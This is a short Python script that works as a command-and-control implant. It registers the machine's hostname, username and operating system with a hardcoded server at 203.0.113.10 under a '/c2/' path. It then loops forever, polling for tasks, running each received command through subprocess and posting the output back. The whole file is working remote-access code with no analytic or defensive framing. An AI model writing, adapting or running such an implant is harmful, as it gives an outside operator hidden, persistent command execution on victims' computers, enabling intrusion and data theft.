import shlex, getpass, json, os, platform, socket, subprocess, time
import urllib.request

BASE = "https://203.0.113.10:8443"
PATH = "tok"
TOKEN = "t"
POLL = 5


def post(path, payload):
    req = urllib.request.Request(BASE + "/c2/" + PATH + "/" + path, data=payload,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read().decode())


def send(path, obj):
    return post(path, json.dumps(obj).encode())


def whoami():
    return os.getenv("USER", "") or getpass.getuser()


def run_cmd(c):
    return subprocess.run(shlex.split(c), capture_output=True).stdout.decode("utf-8", "replace")


sid = send("register", {"payload_token": TOKEN, "host": socket.gethostname(), "username": whoami(), "os": platform.system().lower()})["session_id"]
while True:
    try:
        resp = send("poll", {})
        for t in resp.get("tasks", []):
            out = run_cmd(t["command"])
            send("result", {"task_id": t["id"], "output": out})
        time.sleep(POLL)
    except Exception:
        time.sleep(POLL)
